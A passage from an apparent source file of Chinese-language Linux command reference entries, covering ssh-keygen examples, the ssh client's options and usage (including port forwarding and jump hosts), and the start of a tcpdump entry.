- `-v`：与 -l 配合显示密钥的随机图，用一幅字符画呈现指纹，方便人工快速比对两把公钥是否一致。

- `-E 算法`：指定指纹使用的哈希算法，常用 sha256 和 md5。旧系统或旧文档里的指纹多为 MD5 格式，比对时需要用它切换。

- `-y`：从私钥文件中读取并输出对应的公钥，输出为 OpenSSH 单行公钥格式。适用于私钥还在但公钥文件丢失的情况。

- `-e`：把 OpenSSH 格式的公钥导出为 SECSH 格式，输出以 BEGIN SSH2 PUBLIC KEY 开头的多行文本，供其他类型的 SSH 工具使用。

- `-i`：把 SECSH 格式的公钥转换回 OpenSSH 单行格式，是 -e 的逆操作，便于把外部工具提供的公钥导入到本机使用。

- `-q`：安静模式，生成密钥时不输出点阵进度、指纹和随机图。在脚本中批量生成密钥、不希望终端被无关信息打扰时使用。''',
    examples: '''**交互式生成默认的 RSA 密钥对**

不带任何参数运行，按提示确认保存位置并设置口令，这里三次回车分别表示接受默认路径、输入空口令、再次确认空口令。

```bash
ssh-keygen -t rsa
```

输出：

```
Generating public/private rsa key pair.
Enter file in which to save the key (/home/user/.ssh/id_rsa): 
Created directory \u0027/home/user/.ssh\u0027.
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in /home/user/.ssh/id_rsa
Your public key has been saved in /home/user/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:sk69gerWbXzjykFesc2dmNRX2PZimpoO61zBtPq3TvA user@localhost
The key\u0027s randomart image is:
+---[RSA 2048]----+
|               o.|
|             .. +|
|          o . ..o|
|         o B +oo.|
|      . S B =+o. |
|       B o +o    |
|     .+oB .oE    |
|    .+.o+O=..    |
|   oo .oB=++o.   |
+----[SHA256]-----+
```

输出分为几部分。identification saved 那一行是私钥路径，public key saved 那一行是公钥路径。fingerprint 一行里 SHA256 是哈希算法、冒号后面的一串字符是摘要值、user@localhost 是注释。随机图的边框标明算法 RSA 和位数 2048，底边标明指纹算法 SHA256，中间的字符画由指纹映射而来，只对肉眼比对有意义。

**指定类型位数注释和文件生成密钥**

把全部参数一次性写全，适合脚本里使用。-f 指定路径，-N 用空字符串表示不设口令，因此不会再询问任何问题。

```bash
ssh-keygen -t rsa -b 4096 -C "work@example.com" -f ~/.ssh/id_rsa_work -N ""
```

输出：

```
Generating public/private rsa key pair.
Your identification has been saved in /home/user/.ssh/id_rsa_work
Your public key has been saved in /home/user/.ssh/id_rsa_work.pub
The key fingerprint is:
SHA256:c8TQhY3H5k7mPzL9nV2xW1aB6dF4gR0sKjNuE7yQwIo work@example.com
The key\u0027s randomart image is:
+---[RSA 4096]----+
|        .+oo=.   |
|      .o o=X+o   |
|     o  o=*+=.   |
|    . .  +o+     |
|   .  .  S .     |
|  .  ...         |
| .    ..         |
|   .  ..         |
|    ..           |
+----[SHA256]-----+
```

这里 -b 4096 让 RSA 密钥长度提升到 4096 位，随机图边框中的 4096 也印证了这一点。注释 work@example.com 出现在指纹行末尾，并且会被写进公钥文件末尾。

**生成 ed25519 密钥**

ed25519 位数固定，不需要 -b，-C 仍可用来加注释，生成速度通常比 RSA 快很多。

```bash
ssh-keygen -t ed25519 -C "web@example.com" -f ~/.ssh/id_ed25519 -N ""
```

输出：

```
Generating public/private ed25519 key pair.
Your identification has been saved in /home/user/.ssh/id_ed25519
Your public key has been saved in /home/user/.ssh/id_ed25519.pub
The key fingerprint is:
SHA256:FBIYIkLO5IaU06It+dJdbDRHMVu33uOJ7nfZw2qdemc web@example.com
The key\u0027s randomart image is:
+--[ED25519 256]--+
|+++ .ooo=.. .    |
|O= o. o..= . .   |
|oBo  o oo   .    |
|= .   +.   . .   |
| + . o  S   . o  |
|. o .        o o |
| .          . = +|
|           . ..BE|
|           .+++oo|
+----[SHA256]-----+
```

随机图边框显示 ED25519 256，说明这是 256 位的 ed25519 密钥。因为没有指定 -b，即使加上 -b 参数也不会改变这个位数。

**查看公钥文件的内容**

公钥文件只有一行，由算法名、一长串 base64 编码的密钥数据和末尾注释三部分组成。

```bash
cat ~/.ssh/id_rsa.pub
```

输出：

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCcp+nddEpJdG7723/0ruKsytS1ELpBqlpO5RsmfrNVYd1Wnbqk9Z98jBCkfTzfquGvnPvZRLG7CRvPGNrBGw69TQm2KNCMO80Cf3ZajBT7KXUYrJM0Cph3roS2228GEir9sMrYYvErFZlwJLAfMqcXxcFWSm2osNAFReSXKPCdWTSQRXXXx2J/5yJUmr1jhHch0OLleftlnwIOImkEfaoq/4pwBTEboXd3wTEH9QLmlxEJAhhQPDmJAbgmE8hpDgyYoSlAoDYtyIS9SKJ9Y8gZG+qgLzI6/PtXs9I8D7336OIpx7fVytIjcJXjucfQ/Nf31R+U46jYwIsz9pTnHR8x demo@example.com
```

开头 ssh-rsa 是算法标识，中间那段可以安全复制给任何人，末尾 demo@example.com 是注释。复制公钥时应当整行复制，中间不要换行或插入空格。

**查看密钥指纹与随机图**

-l 显示指纹，-v 追加随机图，这是核对两把公钥是否一致的最常用方式。

```bash
ssh-keygen -lv -f ~/.ssh/id_rsa.pub
```

输出：

```
2048 SHA256:sk69gerWbXzjykFesc2dmNRX2PZimpoO61zBtPq3TvA demo@example.com (RSA)
+---[RSA 2048]----+
|               o.|
|             .. +|
|          o . ..o|
|         o B +oo.|
|      . S B =+o. |
|       B o +o    |
|     .+oB .oE    |
|    .+.o+O=..    |
|   oo .oB=++o.   |
+----[SHA256]-----+
```

第一行的四个字段依次是密钥位数 2048、SHA256 指纹、注释 demo@example.com 和密钥类型 RSA。随机图让指纹有了可视形态，把两台机器上的输出并排一看就能判断是否相同。

**从私钥导出公钥**

当公钥文件丢失而私钥还在时，用 -y 从私钥重新推导出公钥。

```bash
ssh-keygen -y -f ~/.ssh/id_rsa
```

输出：

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCcp+nddEpJdG7723/0ruKsytS1ELpBqlpO5RsmfrNVYd1Wnbqk9Z98jBCkfTzfquGvnPvZRLG7CRvPGNrBGw69TQm2KNCMO80Cf3ZajBT7KXUYrJM0Cph3roS2228GEir9sMrYYvErFZlwJLAfMqcXxcFWSm2osNAFReSXKPCdWTSQRXXXx2J/5yJUmr1jhHch0OLleftlnwIOImkEfaoq/4pwBTEboXd3wTEH9QLmlxEJAhhQPDmJAbgmE8hpDgyYoSlAoDYtyIS9SKJ9Y8gZG+qgLzI6/PtXs9I8D7336OIpx7fVytIjcJXjucfQ/Nf31R+U46jYwIsz9pTnHR8x
```

输出是标准 OpenSSH 单行公钥格式，与原公钥文件的区别只是末尾少了注释。要覆盖原公钥文件，可以用重定向把输出写回 ~/.ssh/id_rsa.pub。

**修改已有私钥的口令**

-p 配合 -f 指定私钥，-P 给出旧口令，-N 给出新口令，密钥本身不变。

```bash
ssh-keygen -p -f ~/.ssh/id_rsa -P "oldpass" -N "newpass"
```

输出：

```
Key has comment \u0027demo@example.com\u0027
Your identification has been saved with the new passphrase.
```

第一行回显密钥的注释，第二行确认口令已经更新。因为公钥没有变化，已经安装到远端的公钥无需重新分发，以后使用私钥时改用新口令即可。

**导出与导入 SECSH 格式公钥**

-e 把公钥转成 SECSH 多行格式，-i 把它转回 OpenSSH 单行格式。

```bash
ssh-keygen -e -f ~/.ssh/id_rsa.pub
ssh-keygen -i -f key_secsh.pub
```

输出：

```
---- BEGIN SSH2 PUBLIC KEY ----
Comment: "2048-bit RSA, converted by user@host from OpenSSH"
AAAAB3NzaC1yc2EAAAADAQABAAABAQCcp+nddEpJdG7723/0ruKsytS1ELpBqlpO5RsmfrNVYd1Wnbqk9Z98jBCkfTzfquGvnPvZRLG7CRvPGNrBGw69TQm2KNCMO80Cf3ZajBT7KXUYrJM0Cph3roS2228GEir9sMrYYvErFZlwJLAfMqcXxcFWSm2osNAFReSXKPCdWTSQRXXXx2J/5yJUmr1jhHch0OLleftlnwIOImkEfaoq/4pwBTEboXd3wTEH9QLmlxEJAhhQPDmJAbgmE8hpDgyYoSlAoDYtyIS9SKJ9Y8gZG+qgLzI6/PtXs9I8D7336OIpx7fVytIjcJXjucfQ/Nf31R+U46jYwIsz9pTnHR8x
---- END SSH2 PUBLIC KEY ----
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCcp+nddEpJdG7723/0ruKsytS1ELpBqlpO5RsmfrNVYd1Wnbqk9Z98jBCkfTzfquGvnPvZRLG7CRvPGNrBGw69TQm2KNCMO80Cf3ZajBT7KXUYrJM0Cph3roS2228GEir9sMrYYvErFZlwJLAfMqcXxcFWSm2osNAFReSXKPCdWTSQRXXXx2J/5yJUmr1jhHch0OLleftlnwIOImkEfaoq/4pwBTEboXd3wTEH9QLmlxEJAhhQPDmJAbgmE8hpDgyYoSlAoDYtyIS9SKJ9Y8gZG+qgLzI6/PtXs9I8D7336OIpx7fVytIjcJXjucfQ/Nf31R+U46jYwIsz9pTnHR8x
```

前半段是导出结果，以 BEGIN 与 END 两行包裹，注释单独占一行；后半段是导入结果，重新变成以 ssh-rsa 开头的单行。两次转换不改变密钥数据本身，用 -l 检查会得到相同的指纹。

**查找 known_hosts 中的主机密钥**

-F 按主机名检索已知主机文件，输出中带 # 的一行说明命中位置。

```bash
ssh-keygen -F example.com
```

输出：

```
# Host example.com found: line 1 
example.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGk9xQ2vB7nLp0WtYzR4sM8cJ1dH6fU3aKq9eZ5nR7 example.com
```

第一行指出记录在 known_hosts 的第 1 行，第二行是完整记录，字段依次为主机名、算法 ed25519 和公钥数据。如果主机用了非默认端口，检索时方括号形式如 [example.com]:2222。

**移除 known_hosts 中的旧主机密钥**

远程主机重装后密钥变化，先用 -R 清掉旧记录，下次连接会重新登记新密钥。

```bash
ssh-keygen -R example.com
```

输出：

```
# Host example.com found: line 1
/home/user/.ssh/known_hosts updated.
Original contents retained as /home/user/.ssh/known_hosts.old
```

第一行说明被删记录的位置，第二行确认文件已更新，第三行说明原内容被保留在 .old 备份里。如果担心误删，可以先查看备份文件再决定是否恢复。''',
  ),
  LinuxCommand(
    name: 'ssh',
    category: CategoryId.network,
    function: '加密登录远程主机并在其上执行命令',
    basicUsage: '''```bash
ssh [选项] [user@]host [命令 [参数...]]
```

ssh 是用来登录远程主机的客户端，它把会话中的一切——包括输入的口令和命令输出——都加密后经网络传输，因此即使链路被人监听也看不到明文内容。最基础的用法是 ssh user@host，连上之后你会获得远程主机上的一个 shell，随后敲的每一条命令都在那台机器上执行，屏幕上的输出也来自那台机器。用户名可以省略，此时用本地当前用户名；也可以只写主机名，效果相同。如果想让目标主机的配置生效，更推荐把主机信息预先写进 ~/.ssh/config，之后只要 ssh 一个简短的别名即可。

认证方式主要有两种。一种是密码认证，连接时提示输入远程账户的口令；另一种是公钥认证，本地持有私钥、远端 authorized_keys 里存放对应公钥，匹配成功即可直接登录，无需每次输入口令。公钥认证更适合自动化和批量管理，也更容易通过禁用密码登录来抵御暴力破解。首次连接一台新主机时，ssh 会把对方的主机密钥指纹展示给你并询问是否信任，确认后该主机的密钥会被记录到 ~/.ssh/known_hosts，以后再连就不再询问；如果某天指纹突然变了，ssh 会发出强烈警告，因为这可能是中间人攻击的迹象，也可能是服务端重装系统，必须核实后再决定是否继续。

除了交互式登录，ssh 还可以在主机名后面直接跟一条命令，例如 ssh user@host \u0027uptime\u0027，这条命令会在远端执行并把输出送回本地，执行完自动退出。这个特性是脚本远程运维的基础，配合公钥认证就能实现无人值守的批量操作。ssh 的另一个重要能力是端口转发：本地转发 -L 把本地端口的流量经加密通道送到远端某个服务，远程转发 -R 反过来把远端端口的流量引到本地，动态转发 -D 则在本地开一个 SOCKS 代理，由远端根据请求决定真正去连哪里。三者配合 -N（不执行命令）和 -f（后台运行），可以搭出安全的内网访问通道。

图形界面方面，-X 和 -Y 可以把远程的图形程序显示在本地屏幕上，其中 -Y 是可信转发、限制更少但也更危险，能访问本地 X 服务器的全部权限；-A 则把本地 ssh-agent 转发到远端，让你在远程会话里继续使用本地密钥。这些功能便利但都扩大了信任边界，只应在可信的对端上开启。

最后要提醒，所有连接参数既可以用命令行选项给出，也可以写在 ~/.ssh/config 里按主机分组管理，~/.ssh/config 还能配置端口、用户、密钥、跳板机、心跳等几乎所有细节。命令行选项的优先级高于配置文件，便于临时覆盖；-G 可以在实际连接前打印出最终生效的配置，是排查"为什么连不上"的利器。''',
    options: '''- `-p port`：指定连接远程主机的端口，默认 22。远程 sshd 改过端口时必须显式指定，例如 ssh -p 2222 alice@host。注意 ssh 用小写 -p，而 scp 和 sftp 用大写 -P，三者不要混用。

- `-i identity_file`：指定公钥认证使用的私钥文件，可多次使用以尝试多个密钥。不指定时 ssh 会依次尝试 ~/.ssh/id_rsa、~/.ssh/id_ecdsa、~/.ssh/id_ed25519 等默认文件；也可以指定公钥文件，以便使用 ssh-agent 中已加载的对应私钥，例如 ssh -i ~/.ssh/id_ed25519 alice@host。

- `-l login_name`：指定远程登录用户名，效果等同于在主机名前写 user@。例如 ssh -l alice host 等价于 ssh alice@host。当主机参数由脚本拼接、不便写成 user@host 形式时更常用。

- `-v`：详细模式，打印连接、认证和配置过程的调试信息。用于排查连不上、认证失败或配置不生效的问题。可重复以增加详细程度，-vv 表示更高一级，-vvv 最详细（最多三个 v）。

- `-vv`：等价于两个 -v，输出比 -v 更细的协商与认证信息。排查公钥认证为什么没被接受、代理转发是否生效时常看到这个级别。

- `-N`：不执行远程命令，只建立连接。专门用于端口转发场景，配合 -L、-R、-D 使用，这样登录上去后不会开启远程 shell，也不会一断就退出。

- `-f`：在执行远程命令之前让 ssh 转入后台运行，隐含 -n（把 stdin 重定向到 /dev/null）。常和 -N 一起用于后台端口转发；若同时设置了 ExitOnForwardFailure=yes，会等所有转发端口都建立成功后再转入后台。

- `-L [bind_address:]port:host:hostport`：本地端口转发。在本地监听指定端口，收到的连接经加密通道送到远端侧的 host:hostport。例如 ssh -L 8080:internal.example.com:80 alice@jump 让你访问本地 8080 就等于访问内网机器的 80 端口。bind_address 省略时只绑定本地回环地址，写 localhost 明确本地可用，写空地址或 * 则监听所有接口（受 GatewayPorts 限制）；特权端口只有 root 能绑定，IPv6 地址要用方括号包起来。

- `-R [bind_address:]port:host:hostport`：远程端口转发。在远端服务器上监听一个端口，把收到的连接经加密通道转回本地侧的 host:hostport，让外界通过远端机器访问你本地的服务。例如 ssh -R 8080:localhost:3306 alice@host 把远端 8080 映射到本地 MySQL。远端监听默认只绑定回环地址，要对外开放需服务端开启 GatewayPorts；port 写 0 时由服务端动态分配端口。

- `-D [bind_address:]port`：本地动态端口转发，在当前支持 SOCKS4 和 SOCKS5，ssh 本身充当 SOCKS 服务器。例如 ssh -D 1080 alice@host 后在浏览器里配置 SOCKS 代理指向本地 1080 端口，浏览流量就会经远端主机转发，目标地址由浏览器请求决定而非命令行固定。适合在不安全网络里安全地代理上网，或访问只有远端能到达的多个内网服务。

- `-C`：请求压缩所有数据，包括 stdin、stdout、stderr 以及转发的 X11、TCP 和 Unix 域连接，算法与 gzip 相同。慢速链路上传输大量文本时有用，快速网络下压缩解压的开销反而可能让速度下降。

- `-X`：启用 X11 转发，把远程图形程序显示在本地，默认受 X11 SECURITY 扩展的限制。适合偶尔运行单个图形工具；man page 明确提醒应谨慎启用，因为远端程序能够访问本地 X 服务器。

- `-Y`：启用可信的 X11 转发，不受 X11 SECURITY 扩展约束，兼容性更好但权限更大。只对完全可信的远端程序和主机使用，否则本地 X 会话可能被监视或操控。

- `-A`：启用认证代理转发，把本地 ssh-agent 暴露到远端，让你在远程会话里用本地密钥认证到其他主机。极大方便跳板机场景，但有明确的安全风险：能访问远端 agent socket 的人可以用本地 agent 里的身份进行认证，除非确有必要不要开启。

- `-o option`：以 ssh_config 配置文件的格式给出选项，用于没有单独命令行开关的配置项。常见用法包括 -o StrictHostKeyChecking=no（首次连接免确认）、-o ConnectTimeout=10（连接超时）、-o ServerAliveInterval=60 与 -o ServerAliveCountMax=3（心跳保活）、-o Port=2222 等。完整选项及取值见 ssh_config。

- `-J destination`：先连接指定的跳板机，再从跳板机建立到最终目标的 TCP 转发，是 ProxyJump 配置指令的快捷方式，多个跳板机用逗号分隔。例如 ssh -J jump.example.com alice@10.0.0.5，目标主机只能经堡垒机访问时非常方便。

- `-b bind_address`：使用本机指定的地址作为连接的源地址，仅在主机有多个地址或网卡时有用，例如 ssh -b 192.168.1.5 alice@host 强制从这个 IP 出去。

- `-4`：强制只使用 IPv4 地址解析和连接，例如 ssh -4 alice@host。主机同时有两类地址而你想明确走 IPv4 时用。

- `-6`：强制只使用 IPv6 地址解析和连接，例如 ssh -6 alice@host，仅在双方都支持 IPv6 时可用。

- `-a`：禁用认证代理连接的转发，与 -A 相反，用于显式关闭可能由配置开启的转发。

- `-c cipher_spec`：指定会话加密算法，多个算法用逗号分隔并按优先顺序排列。用于满足合规要求或与只支持特定算法的老旧服务端兼容。

- `-E log_file`：把调试日志追加写入指定文件而不是输出到标准错误。排查问题时想把日志留档供事后分析很有用。

- `-e escape_char`：设置伪终端会话的转义字符，默认是 ~。连接卡住时，先按回车再按 ~ 再按 . 可以立即断开会话；设为 none 可彻底禁用转义。

- `-F configfile`：指定替代的用户级配置文件。指定了该文件后会忽略系统级的 /etc/ssh/ssh_config；写 none 表示完全不读取任何配置文件。

- `-g`：允许远程主机连接到本地的转发端口。使用连接复用时必须在 master 进程上指定才生效；开放前要清楚谁会连进来。

- `-G`：计算并打印最终生效的配置然后退出，会处理 Host 和 Match 配置块但不真正连接。排查某项配置为何没生效时非常好用，例如 ssh -G alice@host | grep port。

- `-I pkcs11`：指定用于 PKCS#11 令牌的共享库，以便从硬件令牌（如智能卡、USB Key）中取得认证密钥，用于高安全要求的场景。

- `-m mac_spec`：指定消息认证码（MAC）算法列表，多个用逗号分隔，按优先顺序排列。

- `-M`：把客户端置于连接复用的 master 模式，让后续连接通过同一个 TCP 连接进行，减少重复认证开销。多个 -M 会在改变复用状态前要求确认。

- `-n`：把 stdin 重定向到 /dev/null，防止 ssh 读取标准输入。后台运行或只做转发时通常需要它，-f 已经隐含这个行为。

- `-O ctl_cmd`：控制已存在的连接复用 master 进程。可用的控制命令有 check、forward、cancel、proxy、exit、stop，例如 ssh -O exit -S /tmp/sock alice@host 关闭复用连接。

- `-P tag`：指定一个标签，用于 ssh_config 中基于 Tag 和 Match 的条件配置，便于对同一主机按场景应用不同设置。

- `-q`：静默模式，抑制大多数警告和诊断信息。适合脚本中让输出干净，但排错时不要使用。

- `-s`：请求调用远程系统上的子系统，例如 ssh -s alice@host sftp 用于启动 SFTP 子系统，通常由其他工具在底层调用。

- `-S ctl_path`：指定连接复用使用的控制套接字路径，写 none 禁用连接共享。配合 -M 和 -O 使用。

- `-t`：强制分配伪终端，即使本地没有终端也分配；多个 -t 会无条件强制分配。远程交互式程序或需要终端的工具需要它。

- `-T`：禁止分配伪终端。执行单条非交互命令默认即如此；当命令因没有终端而报错但你不想要终端时可用它明确关闭。

- `-V`：显示 ssh 版本号并退出，用于确认客户端版本。

- `-W host:port`：把客户端的标准输入和输出经安全通道转发到指定的 host:port，不做交互式登录。常被 ProxyCommand 等机制在底层利用。

- `-w local_tun[:remote_tun]`：请求在两端建立 tun 设备隧道，用于构建基于 SSH 的三层 VPN，需要相应权限和内核支持。

- `-x`：禁用 X11 转发，用于显式覆盖配置中默认开启的转发。

- `-y`：使用 syslog 记录日志，默认写到标准错误输出。''',
    examples: '''**首次连接一台新主机并完成登录**

第一次连某台主机时会先确认主机密钥，确认后写入 known_hosts，随后才进入口令提示和登录横幅。

```bash
ssh alice@192.168.1.10
```

输出：

```
The authenticity of host \u0027192.168.1.10 (192.168.1.10)\u0027 can\u0027t be established.
ED25519 key fingerprint is SHA256:9sL3kT7mQ2vZ1xP4wR8yU6iO5nA1bC3dE7fG9hJ0kLm.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added \u0027192.168.1.10\u0027 (ED25519) to the list of known hosts.
alice@192.168.1.10\u0027s password:
Last login: Sun Nov 22 09:12:03 2026 from 192.168.1.20
[alice@host ~]\$
```

逐行含义：第一行说明这台主机的密钥尚未被信任，括号里是解析出的 IP；第二行给出 ED25519 主机密钥的指纹，应通过带外渠道核对真伪；第三行再次强调该密钥不在任何已知名单中；第四行是确认提问，输入 yes 表示信任并保存；第五行提示主机密钥已永久写入 known_hosts；第六行是远程账户的口令提示，输入时不回显；第七行是服务端打印的上次登录时间，便于发现异常登录；最后一行是远程 shell 提示符，表示登录成功。以后再连同一主机将不再询问，直接到口令提示；若指纹突然变化，ssh 会给出 WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED 的强烈警告，必须核实服务端是否重装或真的遭遇中间人攻击。

**指定用户名、端口并使用指定密钥**

把用户名、端口和私钥一次性写全，适合连接一台配置特殊的主机。

```bash
ssh -l alice -p 2222 -i ~/.ssh/id_ed25519 192.168.1.10
```

-l 指定登录名，-p 指定端口，-i 指定私钥。若密钥有口令会提示输入；若服务端只接受公钥且密钥不匹配，会报 Permission denied (publickey)。用户名也可以写成 alice@192.168.1.10 而省掉 -l。

**登录后在远程执行一条命令**

主机名后面跟命令即可在远端执行并立即拿到输出，无需进入交互 shell。

```bash
ssh alice@192.168.1.10 \u0027uptime && df -h /\u0027
```

输出：

```
 10:35:12 up 21 days,  3:14,  2 users,  load average: 0.08, 0.03, 0.01
Filesystem      Size  Used Avail Use% Mounted on
/dev/sda1        50G   18G   30G  38% /
```

第一行是 uptime 的输出，依次显示当前时间、已运行时长、在线用户数和 1/5/15 分钟的平均负载；后面几行是 df -h / 的输出，显示文件系统、总容量、已用、可用、使用率和挂载点。命令加引号是为了让 && 由远端 shell 解释，若不加引号则 && 会在本地被解释。

**用 -v 和 -vv 排查连接问题**

连不上或认证异常时打开详细输出，观察卡在哪一步。

```bash
ssh -vv alice@192.168.1.10
```

输出片段（节选）：

```
debug2: ssh_connect_direct
debug1: Connecting to 192.168.1.10 [192.168.1.10] port 22.
debug1: Connection established.
debug1: Authentications that can continue: publickey,password
debug1: Offering public key: /home/bob/.ssh/id_ed25519 ED25519
debug2: We sent a publickey packet, wait for reply
debug1: Authentication succeeded (publickey).
```

各行含义：ssh_connect_direct 表示开始直连；Connecting to 显示解析出的 IP 和端口，若一直停在这里说明网络或防火墙不通；Connection established 说明 TCP 已连上；Authentications that can continue 列出服务端接受的认证方式；Offering public key 显示尝试的密钥；等待回复后 Authentication succeeded 表示认证成功。若卡在 Offering public key 之后，通常是公钥未被服务端接受或权限不对。

**只为端口转发建立后台连接**

-N 不执行命令、-f 转入后台，常用于长期维持一条转发通道。

```bash
ssh -N -f -L 8080:internal.example.com:80 alice@jump.example.com
```

这条命令不打印任何输出就回到本地 shell，转发在后台持续工作。若要确保端口真的建立成功再后台化，可加上 -o ExitOnForwardFailure=yes。需要关闭后台进程时用 ps 找到对应 ssh 进程再终止，或用连接复用时通过 -O exit 关闭。

**用本地端口转发访问内网服务**

-L 把本地端口映射到远端能访问的内网地址，访问本地端口就等于访问内网服务。

```bash
ssh -N -L 8080:10.0.0.8:80 alice@jump.example.com
```

建立后在本机浏览器访问 http://localhost:8080，流量会经加密通道送到跳板机，再由跳板机转发到内网 10.0.0.8 的 80 端口。本地监听默认只在回环地址，若需要其他机器也能连这个端口，要加 -g 并确认服务端 GatewayPorts 策略允许。

**用远程端口转发把本地服务暴露给远端**

-R 在远端监听端口并把流量引回本地，适合让远端机器访问你本地开发的服务。

```bash
ssh -N -R 8080:localhost:3000 alice@example.com
```

建立后访问 example.com:8080 就会连到你本地的 3000 端口。远端监听默认只绑定回环地址，别人从外部访问不到；要对外开放需服务端配置 GatewayPorts，并充分评估把本地服务暴露出去的安全风险。若端口被占用，可写 -R 0:localhost:3000 让服务端动态分配并在日志中告知实际端口。

**用动态转发搭建 SOCKS 代理**

-D 在本地开一个 SOCKS 端口，由远端根据每个请求决定目标，适合灵活访问多个内网服务或在公共网络上安全上网。

```bash
ssh -N -D 1080 alice@example.com
```

建立后在浏览器的 SOCKS 代理设置里填 localhost:1080，浏览请求就会经远端主机转发出去，目标网站看到的是远端的 IP。与 -L 只能固定到一个目标不同，-D 的每次连接目标由客户端请求决定，因此一个端口就能代理无数个地址。

**转发远程图形程序到本地显示**

-X 让远程的图形程序显示在本地桌面上，适合偶尔用图形工具查看远端数据。

```bash
ssh -X alice@192.168.1.10
```

登录成功后在远程会话里运行 xeyes、gedit 等图形程序，窗口会出现在本地屏幕上。前提是本地已运行 X 服务器（Linux 桌面通常自带，Windows/macOS 需要相应工具）。-X 受 X11 SECURITY 扩展限制，若某程序因权限不足无法显示，可改用 -Y 的受信转发，但只应对可信程序使用。

**转发 ssh-agent 以便在远端继续使用本地密钥**

-A 把本地 agent 暴露给远端会话，这样从远端再 ssh 到其他机器时无需把私钥复制到远端。

```bash
ssh -A alice@jump.example.com
```

登录跳板机后，在跳板机上执行 ssh bob@internal 可以直接用本地 agent 里的密钥完成认证。便利的同时风险也很明确：跳板机上任何能访问 agent socket 的进程都能用你的身份认证，因此只在完全可信的跳板机上使用，不用时应改用 -a 显式关闭。

**通过跳板机直达内网主机**

-J 一步完成"先连堡垒机、再连内网机"的过程，不必手动登录两次。

```bash
ssh -J alice@jump.example.com alice@10.0.0.5
```

ssh 会先和 jump.example.com 建立连接，再从跳板机转发到 10.0.0.5。多个跳板机用逗号分隔，例如 -J jump1,jump2；跳板机需要允许 TCP 转发（AllowTcpForwarding）。这项功能等价于配置 ProxyJump，但用命令行更临时灵活。

**配置心跳避免连接被中间设备断开**

长连接常被防火墙或 NAT 因空闲而掐断，用 -o 传入心跳参数保持活跃。

```bash
ssh -o ServerAliveInterval=60 -o ServerAliveCountMax=3 alice@192.168.1.10
```

ServerAliveInterval=60 表示若 60 秒内没收到服务端数据就发一个加密的保活探测；ServerAliveCountMax=3 表示连续 3 次探测无响应后 ssh 主动断开。两者配合能在链路悄然中断时让脚本及时退出，而不是挂在半死不活的连接上。注意还有 TCPKeepAlive 选项，它走的是 TCP 层、可被伪造，安全性不如前者。

**用 ~/.ssh/config 简化常用连接**

把主机信息写进配置文件，以后只用别名连接，不必每次敲一长串参数。

```bash
cat >> ~/.ssh/config <<\u0027EOF\u0027
Host prod
    HostName 192.168.1.10
    User alice
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
    ServerAliveInterval 60
EOF
ssh prod
```

Host prod 定义了别名，下面缩进的各项分别指定真实主机名、用户名、端口、私钥和心跳。配置文件权限应为 600，否则 ssh 会拒绝使用。定义后用 ssh -G prod 可以查看最终生效的配置，验证某项是否被其他 Match 块覆盖。

**在慢速链路压缩并减少无关输出**

-C 压缩数据，-q 抑制警告，适合在低带宽环境下执行非交互命令。

```bash
ssh -C -q alice@192.168.1.10 \u0027tar czf - /var/log | wc -c\u0027
```

输出：

```
2048576
```

这里在远端把日志打包压缩后统计字节数，输出只有一个数字 2048576，表示压缩后的字节数。-q 让 ssh 本身不产生额外提示，便于管道处理；-C 对这类已压缩的数据帮助不大，但对未压缩的文本输出能降低传输量。

**强制使用 IPv4 或 IPv6 连接**

主机同时有两类地址时用 -4 或 -6 明确选择，避免自动选路走到不通的那条路径。

```bash
ssh -4 alice@example.com
ssh -6 alice@example.com
```

若 IPv6 路径不通且没有回退机制，显式 -4 往往能立即连上；只有 IPv6 的环境则需要 -6。也可用 -b 指定从本机哪个源地址发出连接，例如多网卡机器上用 -b 192.168.1.5 固定出口。

**查看最终生效配置而不真正连接**

-G 打印计算后的配置，用于确认端口、用户、密钥等究竟取了哪个值。

```bash
ssh -G prod | grep -E \u0027^(hostname|user|port|identityfile) \u0027
```

输出：

```
hostname 192.168.1.10
user alice
port 2222
identityfile ~/.ssh/id_ed25519
```

每行是配置文件中一项的最终取值，顺序可能不同。若某个值和预期不符，通常是被更靠前的 Host 块或命令行选项覆盖，据此调整配置即可，而不必反复试连。''',
  ),
  LinuxCommand(
    name: 'tcpdump',
    category: CategoryId.network,
    function: '在命令行按条件捕获网络数据包并按需解析或保存',
    basicUsage: '''```bash
tcpdump [选项] [过滤表达式]
```

tcpdump 是抓包分析的瑞士军刀：它把流经网卡的数据包原样截获下来，按协议逐层解析，然后把关键字段打印到屏幕上。你输入 `tcpdump` 回车，它就开始逐行吐出经过的数据包，每行描述一个包的来源、去向、协议和 TCP 标志等信息，按 Ctrl-C 停止。它抓取的是真正经过网卡的报文，因此能让你看到网络通信最真实的样子，是排查连接失败、分析协议交互、定位异常流量的首选工具。

抓包需要访问网卡的原始套接字，因此通常需要 root 权限或用 sudo 运行；否则会提示权限不足。若未用 -i 指定接口，tcpdump 会挑选编号最低、已启用且非回环的接口（比如 eth0）；用 -D 可以先列出所有可抓的接口再挑一个。它也能读取别人事先保存的 pcap 文件离线分析，这种场景就不需要特殊权限。

真正让 tcpdump 强大的是过滤表达式。它使用 BPF（伯克利包过滤）语法，可以只关心某个主机、某个端口、某种协议，或者它们的逻辑组合。比如 `host 192.168.1.1` 只看与该主机往来的包，`tcp port 80` 只看 HTTP 流量，`src host A and dst port 53` 只看某台机器发出的 DNS 请求。表达式能写得非常精细，把海量报文收敛到几条你真正关心的记录。

输出控制上有几个高频选择。默认 tcpdump 会把地址解析成名字（DNS 反查、端口转服务名），既慢又可能不准，加 -n 禁止地址解析、加 -nn 连端口服务名也一起禁止，是抓包时几乎必加的组合。加 -v 或 -vv 能看到更详细的协议字段，-X、-XX、-A 则以不同形式展示包的载荷内容。想留证或稍后分析就用 -w 把原始包存成文件，再用 -r 读回来慢慢看。''',
